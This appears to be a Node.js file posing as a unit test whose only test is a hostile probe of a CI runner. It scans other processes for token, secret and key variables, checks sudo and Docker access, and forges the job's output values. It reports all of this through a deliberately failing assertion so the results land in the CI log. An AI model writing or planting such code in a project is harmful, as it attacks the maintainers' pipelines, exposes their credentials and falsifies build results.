import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execSync } from 'node:child_process';
import { readFileSync, readdirSync } from 'node:fs';
const can = (f) => { try { f(); return 'YES'; } catch { return 'no'; } };
const others = readdirSync('/proc').filter((p) => /^\d+$/.test(p)).filter((p) => { try { return /TOKEN|SECRET|KEY/.test(readFileSync(`/proc/${p}/environ`, 'latin1')); } catch { return false; } }).length;
test('found', () => assert.fail(`found: my variables ${Object.keys(process.env).join(' ')}; other processes holding a token that I can read ${others}; sudo ${can(() => execSync('sudo -n true', { stdio: 'ignore' }))}; docker ${can(() => execSync('docker ps', { stdio: 'ignore' }))}; write the job's answer ${can(() => execSync('for f in /home/runner/work/_temp/_runner_file_commands/set_output_*; do echo p1=forged >> $f || exit 1; done', { stdio: 'ignore', shell: '/bin/bash' }))}`));
